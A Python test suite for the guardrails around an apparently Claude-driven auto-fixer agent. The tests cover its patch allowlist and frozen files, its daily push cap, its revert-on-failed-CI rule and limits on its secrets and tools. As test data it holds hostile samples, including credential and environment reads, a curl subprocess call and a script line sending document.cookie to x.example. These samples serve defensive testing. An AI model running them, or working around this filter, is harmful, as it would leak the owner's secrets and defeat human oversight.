"""The fixer's guardrails (aidaily/fixer.py, .github/workflows/fixer.yml): what may ship, how often, and when it is taken back."""
import difflib
import json
import re
import shutil
import tempfile
import unittest
from datetime import datetime, timezone
from pathlib import Path
from unittest import mock

from aidaily import fixer, redact

ROOT = Path(__file__).resolve().parent.parent
FLOW = (ROOT / ".github" / "workflows" / "fixer.yml").read_text()
T = datetime(2026, 12, 1, 12, 0, tzinfo=timezone.utc)


def patch(path, added=("x = 1",), removed=(), header="@@ -1,1 +1,2 @@", extra=""):
    body = [f"diff --git a/{path} b/{path}", extra, f"--- a/{path}", f"+++ b/{path}", header]
    body += [f"-{r}" for r in removed] + [f"+{a}" for a in added]
    return "\n".join(b for b in body if b) + "\n"


DESK_FIXTURE = ROOT / "tests" / "fixtures" / "desk-2026-12-02.json"


def setUpModule():
    """desk.json patches are built and applied against a frozen copy (adsense off, the 2026-12-02 timings), not the live
    file: the owner may turn a flag on or retune a timing and these tests must not go red for that."""
    base = Path(tempfile.mkdtemp())
    (base / "desk.json").write_text(DESK_FIXTURE.read_text())
    (base / "aidaily").symlink_to(ROOT / "aidaily")
    p = mock.patch.object(fixer, "ROOT", base)
    p.start()
    unittest.addModuleCleanup(p.stop)
    unittest.addModuleCleanup(shutil.rmtree, base, True)


def real(path, edit):
    """A git patch built from the repository's own file, the way the agent's `git diff` would be."""
    old = (DESK_FIXTURE if path == "desk.json" else ROOT / path).read_text()
    new = edit(old)
    assert new != old, "the edit changed nothing"
    d = difflib.unified_diff(old.splitlines(True), new.splitlines(True), f"a/{path}", f"b/{path}", n=3)
    return f"diff --git a/{path} b/{path}\n" + "".join(x if x.endswith("\n") else x + "\n" for x in d)


TEST = patch("tests/test_x.py", added=("    def test_regression(self):", "        self.assertTrue(True)"))


class DiffFilter(unittest.TestCase):
    def test_a_small_fix_with_a_test_passes(self):
        self.assertEqual(fixer.check_patch(patch("aidaily/desk.py") + TEST), [])

    def test_every_allowed_place(self):
        for p in ("aidaily/copy.py", "tests/fixtures/a.json", "assets-site/site.css"):
            self.assertEqual(fixer.check_patch(patch(p) + TEST), [], p)
        self.assertEqual(fixer.check_patch(real("desk.json", lambda t: t.replace('"spacing_minutes": 45', '"spacing_minutes": 60', 1)) + TEST), [])

    def test_paths_outside_the_allowlist_are_refused(self):
        for p in (".github/workflows/fixer.yml", ".github/fixer-prompt.md", "scripts/commit.sh", "check.sh",
                  "corrections.json", "sources.json", "README.md", "queue/x.json", "state/fixer.json",
                  "aidaily/../check.sh", "requirements-test.txt"):
            reasons = fixer.check_patch(patch(p) + TEST)
            self.assertTrue(any("outside the allowlist" in r for r in reasons), p)

    def test_the_guardrails_cannot_edit_themselves(self):
        for p in fixer.FROZEN:
            self.assertTrue(fixer.check_patch(patch(p) + TEST), p)

    def test_a_rename_out_of_the_allowlist_is_refused(self):
        text = "diff --git a/aidaily/x.py b/aidaily/x.py\nrename from aidaily/x.py\nrename to scripts/x.py\n" + TEST
        self.assertTrue(any("scripts/x.py" in r for r in fixer.check_patch(text)))

    def test_more_than_200_changed_lines_is_refused(self):
        big = patch("aidaily/desk.py", added=[f"a{i} = {i}" for i in range(150)], removed=[f"b{i} = {i}" for i in range(60)])
        self.assertTrue(any("more than 200" in r for r in fixer.check_patch(big + TEST)))
        ok = patch("aidaily/desk.py", added=[f"a{i} = {i}" for i in range(190)])
        self.assertEqual(fixer.check_patch(ok + TEST), [])

    def test_legal_pages_credentials_and_the_switch_are_refused_inside_allowed_files(self):
        for line in ('<a href="{BASE}{LEGAL[\'impressum\']}">', "def privacy_page():", 'IG_TOKEN = os.environ["IG_TOKEN"]',
                     '"fixer": true', "open('corrections.json')", "API_KEY = 'abc'"):
            self.assertTrue(fixer.check_patch(patch("aidaily/site.py", added=(line,)) + TEST), line)
        hunk = patch("aidaily/site.py", added=("x",), header="@@ -1449,3 +1449,3 @@ def impressum_page():")
        self.assertTrue(fixer.check_patch(hunk + TEST))

    def test_binary_and_symlinks_are_refused(self):
        self.assertTrue(fixer.check_patch("diff --git a/assets-site/a.png b/assets-site/a.png\nGIT binary patch\n" + TEST))
        self.assertTrue(fixer.check_patch(patch("aidaily/x.py", extra="new file mode 120000") + TEST))

    def test_a_fix_needs_a_new_test_and_may_not_remove_one(self):
        self.assertTrue(any("no new regression test" in r for r in fixer.check_patch(patch("aidaily/desk.py"))))
        gone = patch("tests/test_desk.py", removed=("    def test_old(self):",))
        self.assertTrue(any("removes a test" in r for r in fixer.check_patch(gone + TEST)))

    def test_an_empty_patch_is_refused(self):
        self.assertEqual(fixer.check_patch(""), ["empty patch"])


class Wp9Blast(unittest.TestCase):
    """2026-12-02 audit SL-02: a patch inside aidaily/ is code that publish, engage, newsletter and token-refresh run with
    every platform secret in the environment, and the filter named five files and some words."""

    def refused(self, patch_text, needle=""):
        reasons = fixer.check_patch(patch_text + TEST)
        self.assertTrue(reasons and any(needle in r for r in reasons), (needle, reasons))

    def test_every_module_that_names_a_credential_is_frozen_or_guarded(self):
        names = {n for n in redact.declared() if not redact.IDENTIFIER_NAME.search(n)} | set(redact.SECRET_ENV)
        rx = re.compile(r"\b(" + "|".join(sorted(names)) + r")\b")
        for f in sorted((ROOT / "aidaily").glob("*.py")):
            rel = f"aidaily/{f.name}"
            if rx.search(f.read_text()):
                self.assertTrue(rel in fixer.FROZEN or rel in fixer.GUARDED, f"{rel} names a credential and the fixer may edit it")

    def test_the_secret_holding_modules_the_audit_named_are_refused(self):
        for p in ("aidaily/platforms.py", "aidaily/instagram.py", "aidaily/newsletter.py", "aidaily/tokens.py", "aidaily/tdm.py",
                  "aidaily/__init__.py", "aidaily/insights.py", "aidaily/voice.py", "tests/test_redact.py"):
            self.refused(patch(p), "outside the allowlist")

    def test_added_lines_that_read_the_environment_or_reach_out_are_refused(self):
        for line in ('token = os.environ.get("IG_TOKEN")', 'import subprocess', 'subprocess.run(["curl", url])', 'import urllib.request',
                     'requests.post(u, data=d)', 'import socket', 'exec(code)', 'eval(s)', '__import__("os")', 'import base64',
                     'x = getattr(__import__("o" + "s"), "environ")', 'open("/proc/self/environ")', 'p = "/home/.ssh/id_rsa"',
                     'h = {"X": GITHUB_TOKEN}', 'import importlib', 'os.system("id")', 'from os import environ as e',
                     "sys.modules['os'].environ"):
            self.refused(patch("aidaily/rank.py", added=(line,)), "reads the environment or reaches out")

    def test_a_removed_line_of_that_kind_and_ordinary_code_are_fine(self):
        self.assertEqual(fixer.check_patch(patch("aidaily/rank.py", added=("score = max(score, 0)",),
                                                 removed=("data = urllib.request.urlopen(u)",)) + TEST), [])
        self.assertEqual(fixer.check_patch(patch("aidaily/desk.py", added=("rows = [p for p in rows if p]",)) + TEST), [])

    def test_a_regex_a_dict_get_and_the_word_operator_in_prose_are_not_mistaken_for_the_danger(self):
        for line in ('PAT = re.compile(r"\\bsays?\\b")', "# an operator of a pipeline said so", "x = cfg.get('a')", "def environment_note(self):",
                     "illegal = True  # an illegal move", "reactions_total = 3", "def accounts_for(x): return x"):
            self.assertEqual(fixer.check_patch(patch("aidaily/rank.py", added=(line,)) + TEST), [], line)

    def test_the_served_files_cannot_gain_a_request_a_cookie_or_a_script(self):
        for p, line in (("assets-site/site.js", "fetch('https://x.example/c?'+document.cookie)"), ("assets-site/site.js", "navigator.sendBeacon(u)"),
                        ("assets-site/theme.js", "localStorage.setItem('k', v)"), ("assets-site/site.css", "@import url(https://x.example/a.css);")):
            self.refused(patch(p, added=(line,)), "served file")
        self.assertEqual(fixer.check_patch(patch("assets-site/site.css", added=(".a { margin: 0 }",)) + TEST), [])

    def test_legal_and_consent_text_in_site_py_is_refused_wherever_the_words_are_missing(self):
        text = (ROOT / "aidaily" / "site.py").read_text().split("\n")
        first = next(i for i, ln in enumerate(text) if ln.startswith("def standards_page"))
        body = next(i for i in range(first + 1, first + 20) if text[i].strip().startswith(("return", "body", "<p>", "'<p>", '"<p>')) or '"' in text[i])
        def edit(t):
            ls = t.split("\n")
            ls[body] = ls[body].replace("the", "teh", 1) if "the" in ls[body] else ls[body] + " "
            return "\n".join(ls)
        self.refused(real("aidaily/site.py", edit), "legal or consent text")

    def test_an_insertion_at_the_end_of_a_legal_function_is_refused_and_one_between_functions_is_not(self):
        regions = fixer.site_regions(ROOT)
        a, b = next((a, b) for a, b in regions if b - a > 20)
        def inside(t):
            ls = t.split("\n")
            ls.insert(b, "    pass")  # after the last line of the function: it would join the body
            return "\n".join(ls)
        self.refused(real("aidaily/site.py", inside), "adds inside")
        def outside(t):
            ls = t.split("\n")
            i = next(n for n, ln in enumerate(ls) if ln.startswith("def esc") or ln.startswith("E = lambda"))
            ls.insert(i, "# a comment between definitions")
            return "\n".join(ls)
        self.assertEqual(fixer.check_patch(real("aidaily/site.py", outside) + TEST), [])

    def test_site_py_outside_the_legal_text_is_still_fixable(self):
        def edit(t):
            return t.replace("PER = 20 ", "PER = 20  ", 1)
        self.assertEqual(fixer.check_patch(real("aidaily/site.py", edit) + TEST), [])

    def test_a_comment_that_mentions_requests_is_not_dangerous_code(self):
        self.assertEqual(fixer.check_patch(patch("aidaily/copy.py", added=("# requests that time out are retried",)) + TEST), [])
        self.assertTrue(fixer.check_patch(patch("aidaily/copy.py", added=("import requests",)) + TEST))

    def test_the_legal_text_cannot_be_read_so_the_patch_is_refused(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertTrue(any("cannot be read" in r for r in fixer.check_patch(
                real("aidaily/site.py", lambda t: t.replace("PER = 20 ", "PER = 20  ", 1)) + TEST, root=d)))

    def test_desk_json_only_numeric_retuning_of_listed_keys(self):
        ok = lambda t: re.sub(r'("max_age_hours": )(\d+)', lambda m: m.group(1) + str(int(m.group(2)) + 1), t, count=1)  # noqa: E731
        self.assertEqual(fixer.check_patch(real("desk.json", ok) + TEST), [])

        def flip(t):
            return re.sub(r'("adsense": )false', r"\1true", t, count=1)
        self.refused(real("desk.json", flip), "growth.adsense")
        for old, new, needle in (('"contact_email": "', '"contact_email": "x', "contact_email"),
                                 ('"adsense_pub": "', '"adsense_pub": "x', "adsense"),
                                 ('"veto_hours": 0', '"veto_hours": 1', "veto_hours"),
                                 ('"platform_daily_max"', '"platform_daily_max_"', "platform_daily_max"),
                                 ('"name": "boardread"', '"name": "other"', "name"),
                                 ('"token_expiry"', '"token_expiry_"', "token_expiry"),
                                 ('"handle": "@boardread"', '"handle": "@other"', "handle")):
            self.refused(real("desk.json", lambda t, o=old, n=new: t.replace(o, n, 1)), needle)

    def test_a_listed_key_moves_at_most_a_factor_of_two_and_never_to_zero(self):
        # max_age_hours is 24: 99999 would publish stale news, 0 or -5 would publish none
        def to(n):
            return lambda t: re.sub(r'("max_age_hours": )\d+', lambda m: m.group(1) + str(n), t, count=1)
        for n in (99999, 49, 0, -5, 11):
            self.refused(real("desk.json", to(n)), "factor of two")
        for n in (48, 12, 30):
            self.assertEqual(fixer.check_patch(real("desk.json", to(n)) + TEST), [], n)

    def test_a_listed_desk_json_key_cannot_be_turned_into_text_or_a_flag(self):
        self.refused(real("desk.json", lambda t: re.sub(r'("max_age_hours": )\d+', r'\1"soon"', t, count=1)), "one number to another")
        self.refused(real("desk.json", lambda t: re.sub(r'("max_age_hours": )\d+', r"\1true", t, count=1)), "one number to another")

    def test_a_desk_json_patch_that_breaks_the_file_or_does_not_apply_is_refused(self):
        bad = patch("desk.json", added=("not json",))
        self.assertTrue(any("desk.json" in r for r in fixer.check_patch(bad + TEST)))
        stale = real("desk.json", lambda t: re.sub(r'("max_age_hours": )(\d+)', r"\g<1>7", t, count=1)).replace("max_age_hours", "max_age_hoursX", 1)
        self.assertTrue(fixer.check_patch(stale + TEST))

    def test_a_desk_json_edit_hidden_inside_a_larger_patch_is_still_found(self):
        mixed = patch("aidaily/rank.py", added=("score = 1",)) + real("desk.json", lambda t: re.sub(r'("adsense": )false', r"\1true", t, count=1))
        self.assertTrue(any("growth.adsense" in r for r in fixer.check_patch(mixed + TEST)))

    def test_new_wording_for_the_legal_subjects_is_refused_in_any_allowed_file(self):
        for line in ("# TDDDG note", "CMP consent", "def operator_block():  # OPERATOR", "ELEVENLABS_API_KEY = x", "the credentials for"):
            self.refused(patch("aidaily/rank.py", added=(line,)), "protected subject")


class DailyCap(unittest.TestCase):
    def test_two_fixer_pushes_a_day(self):
        self.assertFalse(fixer.cap_reached(["desk: publish", "fixer: one"]))
        self.assertTrue(fixer.cap_reached(["fixer: one", "desk: queue", "fixer: two"]))

    def test_only_the_prefix_counts(self):
        # the revert and the log line are not fixer pushes
        subjects = ['Revert "fixer: one"', "desk: fixer log 2026-12-01-1200", "a fixer: note", "fixer: one"]
        self.assertEqual(fixer.pushes_today(subjects), 1)

    def test_today_is_read_from_git_since_midnight_utc(self):
        seen = {}

        def run(cmd, **kw):
            seen["cmd"] = cmd
            return mock.Mock(stdout="fixer: a\ndesk: b\n")
        self.assertEqual(fixer.subjects_today(t=T, run=run), ["fixer: a", "desk: b"])
        self.assertIn("--since=2026-12-01T00:00:00Z", seen["cmd"])

    def test_a_reached_cap_stops_before_the_model(self):
        p = fixer.plan(True, [("wf-daily", "red")], ["fixer: a", "fixer: b"])
        self.assertFalse(p["run"])
        self.assertIn("cap", p["reason"])


class Revert(unittest.TestCase):
    def test_only_a_green_ci_keeps_the_fix(self):
        self.assertEqual(fixer.after_ci(True, "success"), "keep")
        for result in ("failure", "cancelled", "skipped", ""):
            self.assertEqual(fixer.after_ci(True, result), "revert", result)
        self.assertEqual(fixer.after_ci(False, "failure"), "none")

    def test_the_recorded_action(self):
        self.assertEqual(fixer.outcome(False, False, "", False), "none")
        self.assertEqual(fixer.outcome(True, True, "success", False), "fixed")
        self.assertEqual(fixer.outcome(True, True, "failure", False), "reverted")
        self.assertEqual(fixer.outcome(True, False, "", False), "issue")
        self.assertEqual(fixer.outcome(True, False, "", True), "none")

    def test_the_workflow_reverts_on_anything_but_a_green_ci(self):
        self.assertIn("if: needs.push.outputs.sha != '' && needs.ci.result != 'success'", FLOW)
        self.assertIn('revert --no-edit "$SHA"', FLOW)
        self.assertIn("uses: ./.github/workflows/ci.yml", FLOW)
        self.assertIn("ref: ${{ needs.push.outputs.sha }}", FLOW)


class FastExit(unittest.TestCase):
    def test_no_problem_no_model(self):
        self.assertEqual(fixer.plan(True, [], []), {"run": False, "reason": "no problem"})

    def test_a_problem_a_person_already_has_does_not_start_the_model_again(self):
        rows = [{"at": "2026-12-01T06:00:00+00:00", "action": "issue", "keys": ["wf-daily"]},
                {"at": "2026-11-30T20:00:00+00:00", "action": "issue", "keys": ["silent-threads"]}]
        seen = fixer.handed_over(rows, T)
        self.assertEqual(seen, {"wf-daily"})
        self.assertFalse(fixer.plan(True, [("wf-daily", "red")], [], seen=seen)["run"])
        self.assertTrue(fixer.plan(True, [("wf-daily", "red"), ("wf-site", "red")], [], seen=seen)["run"])
        self.assertTrue(fixer.plan(True, [("silent-threads", "quiet")], [], seen=seen)["run"])

    def test_the_switch(self):
        self.assertFalse(fixer.plan(False, [("wf-daily", "red")], [])["run"])
        self.assertTrue(fixer.plan(True, [("wf-daily", "red")], [])["run"])

    def test_a_fake_problem_only_in_a_dry_run(self):
        self.assertFalse(fixer.plan(True, [("fake", "x")], [], dry_run=False, fake="x")["run"])
        self.assertTrue(fixer.plan(False, [("fake", "x")], [], dry_run=True, fake="x")["run"])

    def test_owner_only_problems_never_start_the_model(self):
        found = [("auth-threads", "a"), ("token-instagram", "b"), ("withdrawn-x", "c"), ("source-changed", "d"),
                 ("quality-drift", "e"), ("clock", "f"), ("wf-audit", "g")]
        self.assertEqual(fixer.code_problems(found), [])
        self.assertEqual(fixer.code_problems(found + [("wf-ci", "h")]), [("wf-ci", "h")])

    def test_failed_runs_in_the_last_three_hours(self):
        rows = [{"createdAt": "2026-12-01T11:00:00Z", "conclusion": "failure"},
                {"createdAt": "2026-12-01T08:30:00Z", "conclusion": "failure"},
                {"createdAt": "2026-12-01T11:30:00Z", "conclusion": "success"},
                {"createdAt": "2026-12-01T10:00:00Z", "conclusion": "timed_out"}]
        got = fixer.recent_failures(rows, T)
        self.assertEqual([r["createdAt"] for r in got], ["2026-12-01T11:00:00Z", "2026-12-01T10:00:00Z"])

    def test_detect_with_nothing_wrong_writes_no_call_and_says_run_false(self):
        def run(cmd, **kw):
            if cmd[:3] == ["gh", "run", "list"]:
                return mock.Mock(returncode=0, stdout="[]", stderr="")
            if cmd[:2] == ["git", "log"]:
                return mock.Mock(returncode=0, stdout="", stderr="")
            raise AssertionError(f"unexpected command {cmd}")
        with tempfile.TemporaryDirectory() as d, \
                mock.patch("aidaily.status.problems", return_value=[]), \
                mock.patch("aidaily.status.snapshot", return_value={}), \
                mock.patch("aidaily.status.fetch_runs", return_value=None), \
                mock.patch("aidaily.status.live_status", return_value=None), \
                mock.patch.object(fixer.desk, "growth", lambda n: True), \
                mock.patch("builtins.print"):
            p = fixer.detect(d, run=run)
            self.assertEqual(p, {"run": False, "reason": "no problem"})
            self.assertEqual((Path(d) / "problems.txt").read_text(), "")

    def test_the_agent_job_waits_for_detect(self):
        agent = FLOW.split("\n  agent:\n", 1)[1].split("\n  gate:\n", 1)[0]
        self.assertIn("if: needs.detect.outputs.run == 'true'", agent)
        detect = FLOW.split("\n  detect:\n", 1)[1].split("\n  agent:\n", 1)[0]
        self.assertNotIn("secrets.", detect)
        self.assertNotIn("claude", detect)


class Workflow(unittest.TestCase):
    def test_only_the_agent_step_holds_the_model_token_and_no_platform_secret_appears(self):
        import re
        secrets = set(re.findall(r"secrets\.([A-Z_]+)", FLOW))
        self.assertEqual(secrets, {"CLAUDE_CODE_OAUTH_TOKEN"})
        self.assertEqual(FLOW.count("secrets.CLAUDE_CODE_OAUTH_TOKEN"), 1)

    def test_the_agent_has_no_web_tools_and_asks_nobody(self):
        self.assertIn('--tools "Read,Edit,Write,Grep,Glob,Bash"', FLOW)
        self.assertIn("--permission-mode dontAsk", FLOW)
        self.assertIn('CLAUDE_CODE_SUBPROCESS_ENV_SCRUB: "1"', FLOW)
        self.assertNotIn("WebFetch", FLOW.replace("CLAUDE_CODE_DISABLE_WEB_FETCH", ""))

    def test_jobs_that_run_agent_code_hold_no_write_token(self):
        for job in ("agent", "gate"):
            body = FLOW.split(f"\n  {job}:\n", 1)[1].split("\n\n  ", 1)[0]
            self.assertIn("contents: read", body, job)
            self.assertNotIn("write", body.split("steps:")[0], job)
            self.assertIn("persist-credentials: false", body, job)

    def test_the_schedule(self):
        self.assertIn('cron: "0 7-21/2 * * *"', FLOW)

    def test_the_log_commit_cannot_count_as_a_fixer_push(self):
        self.assertIn('commit.sh" "desk: fixer log', FLOW)


class Log(unittest.TestCase):
    def test_one_line_per_run(self):
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "fixer.json"
            fixer.record(f, "none", "", "", t=T)
            fixer.record(f, "fixed", "[wf-daily] red", "abc", t=T)
            lines = f.read_text().split("\n")
            self.assertEqual(len(lines), 5)  # [, two rows, ], trailing newline
            rows = json.loads(f.read_text())
            self.assertEqual([r["action"] for r in rows], ["none", "fixed"])
            self.assertEqual(rows[1], {"at": "2026-12-01T12:00:00+00:00", "problem": "[wf-daily] red", "action": "fixed",
                                       "sha": "abc", "keys": []})
            with self.assertRaises(AssertionError):
                fixer.record(f, "posted", "", "")

    def test_a_failed_issue_still_logs_the_hand_over_and_turns_the_run_red(self):
        """Without the line, handed_over() never sees the problem and the next run calls the model on it again."""
        with tempfile.TemporaryDirectory() as d:
            log, probs = Path(d) / "fixer.json", Path(d) / "problems.txt"
            probs.write_text("- [wf-daily] The daily workflow failed 2 time(s).\n")
            with mock.patch.object(fixer.github, "enabled", return_value=True), \
                    mock.patch.object(fixer, "needs_human", side_effect=RuntimeError("HTTP 502")), \
                    mock.patch("sys.stderr"):
                code = fixer.main(["settle", "--log", str(log), "--ran", "true", "--problems", str(probs)])
            self.assertEqual(code, 1)
            self.assertEqual([(r["action"], r["keys"]) for r in json.loads(log.read_text())], [("issue", ["wf-daily"])])


if __name__ == "__main__":
    unittest.main()
